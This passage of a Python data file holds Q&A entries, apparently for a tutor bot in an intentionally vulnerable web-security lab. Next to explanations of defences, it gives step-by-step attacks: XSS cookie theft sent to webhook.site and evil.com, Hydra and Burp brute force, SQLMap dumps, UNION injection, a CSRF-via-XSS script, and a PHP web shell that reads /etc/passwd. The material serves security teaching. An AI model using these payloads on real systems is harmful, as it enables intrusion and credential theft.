    "Step 1: Create a new post with this content: <script>fetch('https://webhook.site/YOUR_ID?c='+btoa(document.cookie))</script> Step 2: When another logged-in user views your post, their browser runs the script. Step 3: Your webhook receives a base64-encoded copy of their cookies. Step 4: Decode it: atob('the_value'). Step 5: In DevTools > Application > Cookies, set the session cookie to the stolen value. Step 6: Refresh. You are now logged in as the victim."),
  q("Login Page","What is cookie tossing?",
    "Cookie tossing is an advanced attack where a subdomain sets a cookie for the parent domain, overriding the legitimate session cookie. If an attacker controls a.example.com they can set a known session ID on .example.com. When the user visits example.com the forged cookie takes precedence. This is a rare edge case but shows why domain scoping matters in cookie configuration."),
  q("Login Page","How does express-session store sessions?",
    "By default express-session stores sessions in memory on the server. Each session has a random session ID stored in the client cookie. The server uses the ID to look up session data in memory. In production this is not ideal because sessions are lost on restart and do not scale across multiple servers. A session store like Redis or a database is used instead. For this lab, in-memory storage is fine since it is a single-server educational app."),
]

#BRUTE FORCE
BRUTE_ENTRIES = [
  q("Login Page","What is a brute force attack?",
    "A brute force attack tries many passwords until it finds the correct one. The attacker uses a wordlist of common passwords (like rockyou.txt with 14 million entries) and an automated tool to try each one against the login form at high speed. Without rate limiting, an attacker can try thousands of passwords per minute. A weak password like 'password123' would be cracked in seconds."),
  q("Login Page","How do I perform a brute force attack using Burp Suite Intruder?",
    "Step 1: Capture a POST /login request in Burp Proxy. Step 2: Send to Intruder (Ctrl+I). Step 3: In Positions tab, clear all, then highlight the password value and click Add. Step 4: In Payloads tab, set type to Simple list and load rockyou.txt. Step 5: Click Start Attack. Step 6: Sort results by response length or status code — a different length or a redirect indicates the correct password. Step 7: Check: raul's password is password123."),
  q("Login Page","What is a dictionary attack vs brute force?",
    "Brute force: tries every possible combination (aaaa, aaab, aaac...). Very slow but guaranteed to work eventually. Dictionary attack: tries words from a list of common passwords and leaked credentials. Much faster because most people use common passwords. In practice dictionary attacks with rockyou.txt (the most common leaked password list) succeed on the majority of real accounts in minutes. Brute force is only used when dictionary attacks fail."),
  q("Login Page","What is Hydra and how do I use it for login brute force?",
    "Hydra is a command-line brute force tool. Basic usage: hydra -l admin -P rockyou.txt localhost http-post-form '/login:username=^USER^&password=^PASS^:Invalid credentials' -t 10 Explanation: -l admin is the username, -P is the password file, the form string shows the endpoint and what an incorrect login looks like, -t 10 means 10 parallel threads. It stops and reports success when the correct password is found."),
  q("Login Page","How does rate limiting stop brute force?",
    "Rate limiting counts how many requests come from the same IP in a time window and blocks excess requests. The secure version uses express-rate-limit: 5 attempts per 15 minutes. After 5 wrong passwords, the IP gets a 429 Too Many Requests response for 15 minutes. Testing 14 million passwords at 5/15min would take 27 years — the attack is effectively impossible. Combined with account lockout after N attempts it provides strong protection."),
  q("Login Page","What is account lockout and what is its downside?",
    "Account lockout disables an account after a certain number of failed attempts (e.g. 10). This stops brute force but has a downside: an attacker can deliberately lock out other users' accounts by repeatedly entering wrong passwords — this is a denial-of-service attack. Rate limiting by IP is generally preferred over lockout because it stops the attacker without harming legitimate users."),
  q("Login Page","What is a credential stuffing attack?",
    "Credential stuffing uses username/password pairs from previous data breaches. Sites like HaveIBeenPwned list billions of leaked credentials. Attackers take these lists and try them against other sites because many people reuse the same password. This is different from brute force: the passwords are real ones people actually use. The defence is unique passwords per site and multi-factor authentication."),
  q("Login Page","How does bcrypt help against brute force offline?",
    "If an attacker steals the database with hashed passwords, they try to crack the hashes offline. Bcrypt is deliberately slow — it takes about 100ms per password check even on fast hardware. With SHA256 you can check billions of hashes per second. With bcrypt you can check thousands. Cracking bcrypt with rockyou.txt takes weeks instead of seconds. The work factor can be increased as hardware improves."),
]


#PASSWORD SECURITY
PASSWORD_ENTRIES = [
  q("Register Page","Why are plaintext passwords dangerous?",
    "The vulnerable app stores passwords as plaintext in the database. If any SQL injection, database backup theft, or server compromise occurs, every password is immediately readable. Worse: most people reuse passwords, so stealing one password lets the attacker log into Gmail, banking, and other services. Plaintext password storage is a CVSS 9.8 Critical vulnerability and violates GDPR."),
  q("Register Page","What is password hashing?",
    "Password hashing is a one-way transformation of a password into a fixed-length string. You cannot reverse the hash to get the password back. When a user logs in, the app hashes the entered password and compares it to the stored hash. If they match, the password is correct. Even if an attacker steals the database, they only get hashes. They must crack each hash individually, which takes time."),
  q("Register Page","What is bcrypt and why is it better than MD5 or SHA256 for passwords?",
    "MD5 and SHA256 are fast hash functions — they can compute billions of hashes per second. This makes them terrible for passwords because they are easy to brute force. Bcrypt is a slow hash function designed specifically for passwords. It has a configurable work factor that makes each hash take about 100ms. It also automatically generates a salt. The secure version uses bcrypt with cost factor 12."),
  q("Register Page","What is a password salt?",
    "A salt is a random value added to the password before hashing. Without salts, two users with the same password get the same hash. An attacker can build a rainbow table (pre-computed hashes for common passwords) and look up all of them instantly. With a unique salt for each user, two identical passwords produce completely different hashes. Bcrypt builds the salt in automatically."),
  q("Register Page","What is a rainbow table attack?",
    "A rainbow table is a pre-computed list of hash values for common passwords. Instead of hashing passwords during an attack, the attacker looks up the hash in the table — nearly instant. Rainbow tables work against unsalted MD5 and SHA256 hashes. Bcrypt defeats rainbow tables because the salt makes every hash unique even for identical passwords, so the attacker cannot pre-compute anything useful."),
  q("Register Page","What password requirements should a secure app enforce?",
    "Minimum 8 characters (NIST recommends 12+), at least one uppercase, one lowercase, one number, one special character. Block common passwords from known wordlists (top 10,000 common passwords). Allow longer passwords — some apps incorrectly cap at 12 characters. Do not force periodic changes unless there is evidence of compromise. The secure version uses express-validator to enforce these requirements on registration."),
  q("Register Page","How does bcrypt work technically?",
    "Bcrypt takes the password and a cost factor (the secure version uses 12). It generates a random 128-bit salt. It runs the password through a modified Blowfish encryption algorithm using the salt, repeated 2^cost times (4096 times for cost 12). The output is a 60-character string containing the algorithm version, cost factor, salt, and hash all in one. When verifying, bcrypt extracts the salt and cost from the stored string and re-hashes the input."),
  q("Login Page","How does the secure version verify passwords?",
    "The secure version uses bcrypt.compare(enteredPassword, storedHash). This function takes the entered plain text password, extracts the salt and cost factor from the stored hash, re-hashes the entry the same way, and returns true if the result matches. It is timing-safe (takes the same time whether the password is right or wrong, preventing timing attacks). The vulnerable version does a direct string comparison of plaintext passwords."),
]


#SECURITY HEADERS
HEADERS_ENTRIES = [
  q("Dashboard","What security headers does the vulnerable app miss?",
    "The vulnerable app does not set: Content-Security-Policy (allows XSS), X-Frame-Options (allows clickjacking), X-Content-Type-Options (allows MIME sniffing), Strict-Transport-Security (forces HTTPS), Referrer-Policy (leaks URLs). OWASP ZAP's scan will report all of these as Medium severity alerts. The secure version adds all of them with the Helmet library in one line."),
  q("Dashboard","What is clickjacking and how is it prevented?",
    "Clickjacking is when an attacker puts your app in an invisible iframe over a button on their site. When you click what looks like a button, you are actually clicking something in the app's iframe. X-Frame-Options: DENY prevents any site from embedding your app in an iframe. Content-Security-Policy: frame-ancestors 'none' does the same in modern browsers. Helmet sets both."),
  q("Dashboard","What is MIME type sniffing and the X-Content-Type-Options header?",
    "MIME sniffing is when a browser guesses a file's type by looking at its content instead of the Content-Type header. If a user uploads an HTML file disguised as a JPEG, and the browser sniffs it as HTML, it could execute scripts in that file. X-Content-Type-Options: nosniff tells the browser to trust the Content-Type header and never sniff. This prevents certain XSS vectors via file uploads."),
  q("Dashboard","What is HSTS (HTTP Strict Transport Security)?",
    "HSTS tells browsers to always use HTTPS for this domain, even if you type http://. It prevents SSL stripping attacks where an attacker downgrades your HTTPS connection to HTTP. The header is: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload. Once a browser sees this header it will refuse to connect over HTTP for 1 year. The secure version sets this with Helmet."),
  q("Dashboard","What does Helmet do in the secure Node.js app?",
    "Helmet is an Express middleware that sets 11 security-related HTTP headers in one line: app.use(helmet()). It sets: Content-Security-Policy, X-Frame-Options (DENY), X-Content-Type-Options (nosniff), Strict-Transport-Security (HSTS), Referrer-Policy (no-referrer), Permissions-Policy, and more. It takes about 5 minutes to add and dramatically reduces attack surface. The vulnerable app does not use Helmet."),
  q("Dashboard","What is Referrer-Policy and why does it matter?",
    "The Referer header tells the destination site what page you came from. Without Referrer-Policy, clicking a link from /admin to an external site sends the Referer: /admin header, revealing that your app has an admin page. Referrer-Policy: no-referrer prevents this. It also stops user session tokens in URLs from leaking to third parties."),
  q("Dashboard","How do I check what security headers a site sends?",
    "Method 1: Open DevTools > Network tab, click any request, look at Response Headers. Method 2: Use OWASP ZAP — it reports missing headers as alerts. Method 3: Use the curl command: curl -I https://webseclab.xyz and read the headers. Method 4: Visit securityheaders.com and enter the URL for an instant A-F grade. The vulnerable app would get an F; the secure app should get an A."),
]


#TOOLS - OWASP ZAP
ZAP_ENTRIES = [
  q("Dashboard","What is OWASP ZAP?",
    "OWASP ZAP (Zed Attack Proxy) is a free, open-source web application security scanner made by OWASP. It acts as a proxy between your browser and the app, capturing all traffic. It then automatically tests every URL and parameter it finds for vulnerabilities like SQL injection, XSS, and missing security headers. It is the most popular free security testing tool and ideal for beginners."),
  q("Dashboard","How do I install OWASP ZAP?",
    "On Mac: brew install --cask owasp-zap or download the installer from zaproxy.org/download. On Windows: download the Windows installer from zaproxy.org/download and run it. On Linux: download the .sh installer or use the Snap package: snap install zaproxy. After installing, launch ZAP and it opens with the Quick Start panel. No configuration is needed for a basic scan."),
  q("Dashboard","How do I run an automated scan with OWASP ZAP?",
    "Step 1: Open ZAP. Step 2: In the Quick Start tab, select Automated Scan. Step 3: Enter the target URL: https://your-vuln.webseclab.xyz Step 4: Click Attack. Step 5: ZAP spiders the site (finds all pages) then runs an active scan (tests each page for vulnerabilities). Step 6: Wait 10-15 minutes. Step 7: Check the Alerts tab for findings sorted by risk level (High, Medium, Low, Informational)."),
  q("Dashboard","What alerts does OWASP ZAP find on the vulnerable app?",
    "A basic unauthenticated scan finds approximately: 5 High severity (SQL injection on login, search, and other forms), 4+ Medium (Missing CSRF tokens, Missing Anti-Clickjacking header, CSP not set, X-Content-Type-Options missing), 5+ Low (Cookie without HttpOnly, Cookie without Secure flag, X-XSS-Protection not set). A full authenticated scan with 20+ alerts adds XSS, IDOR, and path traversal findings."),
  q("Dashboard","How do I run an authenticated scan in OWASP ZAP?",
    "Step 1: In ZAP, go to Tools > Options > HTTP Sessions. Step 2: Manually log in to the app in the ZAP browser. Step 3: ZAP records the session cookie. Step 4: In the Sites panel right-click the target and choose Include in Context. Step 5: Configure the context with the login URL and credentials. Step 6: Run an Active Scan using the context. ZAP will stay logged in and test pages only available to authenticated users, finding many more vulnerabilities."),
  q("Dashboard","How do I read the OWASP ZAP alerts?",
    "In the Alerts tab each alert shows: Risk (High/Medium/Low/Informational), Confidence (certain/likely/possible), the vulnerable URL, the parameter that was attacked, the payload used, the evidence in the response, and a description with remediation advice. Click any alert to expand it. High risk alerts need immediate attention. Export all alerts as a report with Report > Generate Report."),
  q("Dashboard","How do I generate an OWASP ZAP report?",
    "After a scan: Click Report in the top menu, select Generate Report. Choose the format: HTML (readable in browser), PDF, or XML. Select which alerts to include. Choose a save location. The HTML report includes a summary with risk counts, detail for every alert, and remediation recommendations. This is professional-level documentation of the vulnerabilities found."),
  q("Dashboard","What is the difference between passive and active scanning in ZAP?",
    "Passive scanning: ZAP watches traffic as you browse and flags issues it can detect without sending extra requests (missing headers, insecure cookies, information disclosure). No risk to the app. Active scanning: ZAP sends thousands of attack payloads to every parameter it found, actively probing for SQL injection, XSS, command injection, etc. Active scanning can cause errors in the app so only do it against your own test environment."),
  q("Dashboard","What is the ZAP spider?",
    "The ZAP spider crawls the application by following every link, form, and AJAX endpoint it can find, building a map of all URLs. It is the discovery phase before active scanning. ZAP has two spiders: the traditional spider (follows HTML links) and the AJAX spider (runs JavaScript to discover dynamically loaded content). Always spider before scanning to make sure ZAP finds all pages."),
  q("Dashboard","How do I use ZAP to test the search page for SQL injection?",
    "Step 1: In ZAP, manually browse to the search page and submit a search. Step 2: ZAP records the request in History. Step 3: Right-click the search request and choose Active Scan. Step 4: ZAP sends SQL injection payloads to the q parameter automatically. Step 5: A SQL injection alert appears in the Alerts tab with the exact payload that succeeded. Step 6: The alert shows the error or unexpected response that confirmed the injection."),
  q("Dashboard","What is the ZAP fuzzer?",
    "The ZAP fuzzer sends many different payloads to a specific parameter to find vulnerabilities. Step 1: Find a request in History. Step 2: Right-click and choose Fuzz. Step 3: Select the parameter to fuzz. Step 4: Add a payload list (ZAP comes with XSS, SQL injection, and path traversal wordlists). Step 5: Start the fuzzer and look for responses with different sizes or status codes. The fuzzer is more targeted than the full active scanner."),
  q("Dashboard","How does OWASP ZAP compare to Burp Suite?",
    "ZAP: free, open source, good automated scanner, easier for beginners, better for quick automated scans. Burp Suite Community: free, better manual testing tools (Repeater, Intruder, Decoder), industry standard, more control, used by professionals. Burp Suite Pro: paid, adds automated scanner and more features. For this lab: use ZAP first for an automated overview, then use Burp for manual exploitation of the vulnerabilities ZAP finds."),
]


#TOOLS - BURP SUITE
BURP_ENTRIES = [
  q("Dashboard","What is Burp Suite?",
    "Burp Suite is the industry-standard tool for web application penetration testing. It is a proxy that sits between your browser and the target, letting you intercept, read, and modify every HTTP request and response. The Community edition is free and includes: Proxy (intercept traffic), Repeater (resend requests), Intruder (automated attacks), Decoder (encode/decode data), and a basic scanner."),
  q("Dashboard","How do I configure my browser to use Burp Suite as a proxy?",
    "Step 1: Open Burp Suite. In Proxy > Options, confirm it listens on 127.0.0.1:8080. Step 2: In your browser settings, set manual proxy to host 127.0.0.1 port 8080 for both HTTP and HTTPS. Step 3: Visit http://burpsuite in your browser and download the PortSwigger CA certificate. Step 4: Install the certificate as a trusted CA in your browser. Now Burp can intercept HTTPS traffic too. Or just use the Burp browser (already configured)."),
  q("Dashboard","How do I intercept a login request with Burp?",
    "Step 1: In Burp, go to Proxy > Intercept and click 'Intercept is on'. Step 2: In your browser go to the login page and fill in credentials. Step 3: Click Login. Step 4: The request appears in Burp before it reaches the server. Step 5: You can see the username and password in the POST body. Step 6: Modify the username to admin'-- and click Forward. Step 7: Intercept off to let the rest of traffic flow normally."),
  q("Dashboard","What is Burp Repeater and how do I use it?",
    "Repeater lets you send the same request many times with different modifications without going through the browser each time. Step 1: In Proxy History, right-click a request and choose 'Send to Repeater'. Step 2: In Repeater, modify the request (change parameters, headers, add payloads). Step 3: Click Send. Step 4: The response appears on the right. Step 5: Keep modifying and resending. Perfect for testing SQL injection payloads one at a time."),
  q("Dashboard","What is Burp Intruder and when do I use it?",
    "Intruder automates attacks against specific parameters. Use it for brute force, fuzzing, and IDOR enumeration. Step 1: Send a request to Intruder. Step 2: In Positions tab, mark which values should vary. Step 3: In Payloads tab, load a wordlist or number range. Step 4: Start Attack. Step 5: Sort results by response length or status code to find hits. The Community edition rate-limits Intruder — Burp Pro removes this limit."),
  q("Login Page","How do I use Burp Intruder to brute force the login?",
    "Step 1: Capture POST /login in Burp and send to Intruder. Step 2: Clear default positions. Step 3: Highlight the password value and click Add. Step 4: In Payloads, set type to Simple list and paste common passwords: password, password123, admin123, qwerty, 123456. Step 5: Start Attack. Step 6: Look for the response where the redirect goes to /dashboard instead of back to /login — that is the correct password."),
  q("Dashboard","What is Burp Decoder?",
    "Decoder lets you encode and decode data in various formats: Base64, URL encoding, HTML encoding, hex, and more. It is useful when: a parameter value looks like Base64 and you want to decode it, you need to encode a payload to bypass filters, or you want to understand what an obfuscated value contains. Type or paste the value, select the encoding, and click decode or encode."),
  q("Search Page","How do I use Burp to test SQL injection manually?",
    "Step 1: Capture a GET /search?q=test request and send to Repeater. Step 2: Change q=test to q=' (single apostrophe). Step 3: Send. If you see a database error, injection is confirmed. Step 4: Try q=' OR 1=1-- and look for all posts returned. Step 5: Try q=' UNION SELECT null,username,password FROM users-- and look for user data in the results. Repeater lets you refine your payload until you get the output you want."),
  q("Dashboard","How do I use Burp to generate a CSRF PoC?",
    "Step 1: Capture a state-changing POST request (e.g. POST /profile/edit). Step 2: Right-click the request in Proxy History. Step 3: Select 'Engagement tools' > 'Generate CSRF PoC'. Step 4: Burp creates an HTML page with a form that auto-submits the same request. Step 5: Save the HTML and open it in a browser while logged in to the app in another tab. Step 6: If the change happens, CSRF is confirmed."),
  q("Dashboard","What is the Burp Suite scanner in the Community edition?",
    "The Community edition has a passive scanner that automatically flags issues as you browse: insecure cookies, interesting headers, and obvious injection points. It does not do active scanning (sending attack payloads) — that is a Burp Pro feature. The passive scanner findings appear in the Target > Site Map > Issues panel. For active scanning use ZAP alongside Burp Community."),
  q("File Upload","How do I use Burp to bypass file upload restrictions?",
    "Step 1: Try uploading a blocked file type (e.g. shell.php). Step 2: In Burp Proxy, intercept the upload request. Step 3: Find the Content-Type header — it says application/x-php. Step 4: Change it to image/jpeg. Step 5: Forward the request. Step 6: If the app only checks the Content-Type header and not the extension, the upload succeeds. This technique bypasses basic MIME type validation."),
  q("Dashboard","What is the Burp collaborator?",
    "Burp Collaborator is a server hosted by PortSwigger that helps detect blind server-side vulnerabilities. You generate a unique collaborator URL and use it as a payload. If the server makes a request to that URL (e.g. via SSRF or blind SQL injection), your Burp instance is notified. Collaborator is only available in Burp Suite Professional. In Community you can use webhook.site or interactsh as a free alternative."),
  q("Dashboard","How do I save a Burp request to a file for use with SQLMap?",
    "Step 1: In Burp Proxy History, find the request you want to test. Step 2: Right-click the request. Step 3: Choose 'Save item' or 'Copy to file'. Step 4: Save as login.txt. Step 5: The file contains the full raw HTTP request including headers and body. Step 6: Pass it to SQLMap: sqlmap -r login.txt --batch --dbs. SQLMap parses the file and tests all parameters it finds."),
]


#TOOLS - SQLMap
SQLMAP_ENTRIES = [
  q("Search Page","What is SQLMap?",
    "SQLMap is an open-source tool that automatically detects and exploits SQL injection vulnerabilities. You give it a URL or a captured HTTP request and it tests every parameter for all types of SQL injection: error-based, UNION-based, blind boolean, time-based, and stacked queries. Once injection is found it can dump the entire database automatically. It supports dozens of databases including SQLite, MySQL, PostgreSQL, and MSSQL."),
  q("Search Page","What is the basic SQLMap command to test a URL?",
    "sqlmap -u 'https://your-vuln.webseclab.xyz/search?q=test' --dbs --batch Explanation: -u is the target URL, --dbs tells SQLMap to enumerate databases once injection is found, --batch answers all prompts automatically (no keyboard input needed). SQLMap outputs its findings in real time. Expected result: it finds injection in the q parameter and lists the database names."),
  q("Login Page","How do I use SQLMap with a Burp request file?",
    "Step 1: In Burp Suite capture a POST /login request. Step 2: Right-click and save to login.txt. Step 3: Run: sqlmap -r login.txt --batch --dbs Step 4: SQLMap tests all POST parameters (username and password) for injection. Step 5: Once it finds injection, run: sqlmap -r login.txt --batch --dump to extract all data. This method is more reliable than the -u flag for POST requests."),
  q("Search Page","How do I dump the users table with SQLMap?",
    "Step 1: Find the database name: sqlmap -u 'URL/search?q=test' --dbs --batch Step 2: List tables: sqlmap -u 'URL/search?q=test' -D vulnerable_db --tables --batch Step 3: Dump the users table: sqlmap -u 'URL/search?q=test' -D vulnerable_db -T users --dump --batch Step 4: SQLMap outputs all rows including usernames and plaintext passwords. Step 5: Expected result: you see admin/admin123, raul/password123, luca/qwerty."),
  q("Search Page","What does the --batch flag do in SQLMap?",
    "The --batch flag makes SQLMap non-interactive — it automatically accepts the default answer to every question. Without it, SQLMap pauses and asks things like 'Do you want to test this parameter? [Y/n]' which requires keyboard input. With --batch you can start the tool and walk away. Use it for automated testing. For your first run without --batch you can see what SQLMap is asking and learn from its questions."),
  q("Search Page","What is the --level and --risk option in SQLMap?",
    "Level controls how many tests SQLMap runs. Level 1 (default): tests the most common cases. Level 5: tests rare edge cases and more parameters including cookies and headers. Risk controls how aggressive the payloads are. Risk 1 (default): safe payloads unlikely to modify data. Risk 3: includes heavy UPDATE and DELETE payloads that could damage data. Start with defaults. Increase level if default finds nothing."),
  q("Search Page","What does SQLMap output look like when it finds SQL injection?",
    "SQLMap prints: [INFO] testing parameter 'q' for SQL injection vulnerabilities, then the injection type found e.g. [INFO] parameter 'q' is 'Generic UNION query (NULL) - 1 to 4 columns' injectable. Then it lists available databases. A green [PAYLOAD] line shows exactly what payload triggered the injection. If it fails on all tests it prints: 'all tested parameters do not appear to be injectable.'"),
  q("Login Page","What happens if SQLMap cannot find injection?",
    "Try these steps: 1) Increase level: --level=3 2) Increase risk: --risk=2 3) Specify the injection technique: --technique=BEUSTQ 4) Add a delay to avoid rate limiting: --delay=1 5) If testing HTTPS, add --ignore-ssl 6) Try a fresh Burp request file in case the session expired. If it still finds nothing the parameter is likely not injectable (or the secure version is being tested)."),
  q("Search Page","How long does a SQLMap scan take?",
    "A basic scan with --batch on a local app takes 2-5 minutes. With --level=5 and --risk=3 it can take 20-30 minutes. Blind time-based injection is the slowest — SQLMap delays the database response per character, which can take many seconds per character. Adding --threads=5 speeds it up by running tests in parallel. Against the vulnerable app a default scan finds injection in under 2 minutes."),
  q("Search Page","Can SQLMap be used on the secure version?",
    "You can run SQLMap against the secure version: sqlmap -r secure-login.txt --batch Expected result: [WARNING] all tested parameters do not appear to be injectable. SQLMap tries the same payloads but the parameterized queries in the secure version make all of them fail — the database treats every input as literal data, not SQL code. This is a great demonstration of how parameterization works."),
  q("Login Page","What is a stacked query SQL injection?",
    "Stacked queries use a semicolon to run multiple SQL statements in one input: 1; DROP TABLE users-- In databases that support stacked queries (not all do), this deletes the users table entirely. SQLite does not support stacked queries so this does not work in this app. MySQL and PostgreSQL do support them. SQLMap tests for stacked queries automatically when you use --technique=S."),
]


#OWASP TOP 10 CONCEPTS
OWASP_ENTRIES = [
  q("Dashboard","What is the OWASP Top 10?",
    "The OWASP Top 10 is a list of the 10 most critical web application security risks, updated every few years by the Open Web Application Security Project. It is based on real vulnerability data from thousands of applications. The current edition is OWASP Top 10:2021. The list covers: A01 Broken Access Control, A02 Cryptographic Failures, A03 Injection, A04 Insecure Design, A05 Security Misconfiguration, A06 Vulnerable Components, A07 Auth Failures, A08 Integrity Failures, A09 Logging Failures, A10 SSRF. This app demonstrates A01-A07."),
  q("Dashboard","What is A01 Broken Access Control?",
    "A01 is the top web vulnerability — it means users can do things they should not be allowed to do. Examples in this app: any logged-in user can access /admin (should be admin only), any user can edit another user's post (should only edit their own), any user can view any profile with a different ID. The fix is always server-side ownership and role checks on every protected action."),
  q("Dashboard","What is A02 Cryptographic Failures?",
    "A02 covers sensitive data exposed because of weak or missing encryption. In this app: passwords are stored in plaintext (no hashing), there are no HTTPS requirements in the session cookie. Real-world examples: sending passwords over HTTP, using MD5 for password hashing, storing credit card numbers in plaintext. The fix: bcrypt for passwords, HTTPS for all traffic, encrypting sensitive database fields."),
  q("Dashboard","What is A03 Injection?",
    "A03 covers SQL injection, XSS (HTML injection), command injection, and similar attacks where untrusted data is sent to an interpreter. In this app: SQL injection on login and search, stored XSS in posts and comments. SQL injection lets attackers read the entire database. XSS lets attackers steal sessions. The fix: parameterized queries for SQL, output encoding and sanitization for HTML."),
  q("Dashboard","What is A04 Insecure Design?",
    "A04 is about architectural flaws — security problems baked into the design, not just implementation bugs. For example: designing a system with no concept of user roles, building an API that returns full user objects including passwords by default, or designing a file storage system that serves files by original filename. These require design changes, not just code fixes. The CVSS dashboard and per-session container isolation in this platform are secure design choices."),
  q("Dashboard","What is A05 Security Misconfiguration?",
    "A05 covers incorrectly configured settings. In this app: verbose error pages showing stack traces, missing security headers, default credentials still active, debug mode in production. Other real-world examples: default admin passwords on routers, open S3 buckets, unnecessary services running on servers. The fix: security hardening checklists, disabling what is not needed, and automated configuration scanning."),
  q("Dashboard","What is A07 Identification and Authentication Failures?",
    "A07 covers weak authentication. In this app: no rate limiting (allows brute force), hardcoded session secret, no session regeneration on login (session fixation), session cookie without HttpOnly or Secure flags, year-long session lifetime. The secure version fixes all of these. Real-world examples: default passwords, allowing weak passwords, not expiring sessions after logout."),
  q("Dashboard","What is the CIA triad in security?",
    "CIA stands for Confidentiality, Integrity, and Availability. Confidentiality: only authorized people can read data. SQL injection and XSS violate confidentiality by exposing data. Integrity: data is only changed by authorized people. IDOR and CSRF violate integrity by allowing unauthorized modifications. Availability: the system works when needed. DoS attacks and brute force violate availability. Every security control protects one or more of these three properties."),
  q("Dashboard","What is a CVSS score?",
    "CVSS (Common Vulnerability Scoring System) rates the severity of vulnerabilities on a scale of 0-10. Score 0-3.9: Low. 4.0-6.9: Medium. 7.0-8.9: High. 9.0-10.0: Critical. The score is calculated from: Attack Vector (network is worse than local), Attack Complexity (low is worse), Privileges Required (none is worst), User Interaction (none is worst), and impact on Confidentiality, Integrity, and Availability. SQL injection scores 9.8 Critical because it requires no authentication and fully compromises the database."),
  q("Dashboard","What is penetration testing?",
    "Penetration testing (pentest) is an authorized simulated attack on a system to find security vulnerabilities before real attackers do. A pentester is given permission in writing to attack the target. They use the same tools and techniques as real attackers: Burp Suite, SQLMap, ZAP. They document every finding with: vulnerability description, CVSS score, proof of exploitation, and remediation advice. This lab simulates a pentest exercise."),
  q("Dashboard","What is the difference between a vulnerability and an exploit?",
    "A vulnerability is a weakness in the software — for example, user input is not sanitized before being put in a SQL query. An exploit is the technique used to take advantage of that weakness — for example, typing admin'-- to bypass the login. Not all vulnerabilities have public exploits (unproven vulnerabilities). An exploit turns a theoretical weakness into a real attack."),
  q("Dashboard","What is responsible disclosure?",
    "Responsible disclosure means that when you find a vulnerability in someone else's system you report it to them privately first, giving them time to fix it before making it public. You do not publish or use the vulnerability before the owner has a chance to patch it. Many companies have bug bounty programs that pay researchers who report vulnerabilities responsibly. Always get permission before testing — unauthorized testing is illegal even if you find real bugs."),
]


#COMBINED / CHAINED ATTACKS
COMBINED_ENTRIES = [
  q("Dashboard","How do I perform a full compromise of the vulnerable app step by step?",
    "Step 1: SQL injection on login — type admin'-- to log in as admin without a password. Step 2: Visit /admin to see all users and their plaintext passwords. Step 3: On the search page use UNION injection: ' UNION SELECT null,username,password FROM users-- to confirm all credentials. Step 4: Use the stored XSS in posts to steal sessions from other active users. Step 5: Use the file upload to place a web shell. Step 6: The app is fully compromised: all data read, sessions hijacked, code execution achieved."),
  q("Dashboard","How does XSS lead to session hijacking in a real attack?",
    "Step 1: Attacker creates a post with: <script>fetch('https://evil.com/steal?c='+document.cookie)</script> Step 2: Victim (admin) views the post while logged in. Step 3: Their browser sends the admin session cookie to evil.com. Step 4: Attacker uses DevTools to set the stolen cookie in their browser. Step 5: Attacker refreshes the app and is now logged in as admin. Step 6: No password needed — the session key is the only credential required."),
  q("Dashboard","How does SQL injection chain into complete database compromise?",
    "Step 1: Detect injection — type ' in search and see an error. Step 2: Enumerate database: ' UNION SELECT null,name,null FROM sqlite_master WHERE type='table'-- Step 3: Find the users table. Step 4: Dump it: ' UNION SELECT null,username,password FROM users-- Step 5: All credentials visible. Step 6: Use those credentials to log in to other services (credential stuffing). Step 7: Use admin credentials to upload a web shell for RCE."),
  q("Dashboard","How does a CSRF + XSS combined attack work?",
    "Step 1: Find a CSRF vulnerability on the change-email endpoint. Step 2: Find a stored XSS on the posts page. Step 3: Create a post with XSS that automatically submits the CSRF form: <script>var f=document.createElement('form');f.action='/profile/edit';f.method='POST';var i=document.createElement('input');i.name='email';i.value='attacker@evil.com';f.appendChild(i);document.body.appendChild(f);f.submit();</script> Step 4: Every logged-in user who views the post has their email changed to the attacker's address. Step 5: Trigger password reset to gain account access."),
  q("Dashboard","What is an attack chain and why does it matter?",
    "An attack chain combines multiple lower-severity vulnerabilities to achieve a high-severity impact. For example: a Medium XSS + a Low IDOR might together allow complete account takeover. Real attackers rarely use a single vulnerability — they chain several together. This is why fixing only Critical and High vulnerabilities is not enough. Medium and Low vulnerabilities that look harmless alone can be devastating in combination."),
  q("Dashboard","How does IDOR enable data harvesting at scale?",
    "Step 1: Log in with any account. Step 2: Visit /profile/1, /profile/2, /profile/3... Step 3: Record username, email, and any other exposed information for each user. Step 4: Automate with Burp Intruder: send GET /profile/§1§ with a number range from 1 to 1000. Step 5: Look for 200 responses. Step 6: You now have a full user database without using SQL injection at all. IDOR alone compromises the confidentiality of every user's data."),
  q("File Upload","How does a file upload vulnerability lead to server takeover?",
    "Step 1: Upload a PHP web shell: <?php system($_GET['cmd']); ?> as shell.php. Step 2: The server stores it in the uploads directory and does not validate the extension. Step 3: Visit: /uploads/shell.php?cmd=id — the server runs the id command and shows output. Step 4: Run: /uploads/shell.php?cmd=cat+/etc/passwd to read system files. Step 5: Run: /uploads/shell.php?cmd=ls+/var/www to explore the server. Step 6: Install a persistent reverse shell for ongoing access. This is complete server compromise."),
]


#SECURE VERSION COMPARISONS
SECURE_ENTRIES = [
  q("Login Page","Why can't I bypass login with admin'-- on the secure version?",
    "The secure version uses parameterized queries. The SQL query is: SELECT * FROM users WHERE username = ? AND password = ? The database receives your input admin'-- as the value for the first ? placeholder, not as SQL code. It searches for a user whose username is literally admin'-- (with the apostrophe and dashes as plain text). No such user exists, so login fails. Parameterization makes it impossible to inject SQL through any input."),
  q("New Post","Why does my XSS script not run on the secure version?",
    "Two defences stop it. First, DOMPurify sanitizes the content before saving — it strips all script tags and event handlers, so the database never stores your payload. Second, Helmet sets Content-Security-Policy: script-src 'self' which tells the browser to refuse all inline scripts even if one somehow got stored. Both layers must fail for XSS to work. The secure version has both."),
  q("Edit Post","Why can't I edit another user's post on the secure version?",
    "The secure version fetches the post from the database and compares its user_id with req.session.userId. If they do not match it returns 403 Forbidden before doing anything else. This check happens server-side and cannot be bypassed by changing anything in the browser. The URL /posts/edit/5 will only work if post 5 belongs to the currently logged-in user."),
  q("File Upload","Why does the secure version reject my .exe and .php uploads?",
    "The secure version has a whitelist: only .jpg, .jpeg, .png, .gif, and .pdf are accepted. Both the extension and the actual file content (MIME type from magic bytes) are checked. The filename is discarded and replaced with a random UUID. So even if you change the extension to .jpg, the MIME check reads the actual file bytes and rejects non-image content. Only genuinely valid image files pass both checks."),
  q("Admin Panel","Why can't I access /admin as a regular user on the secure version?",
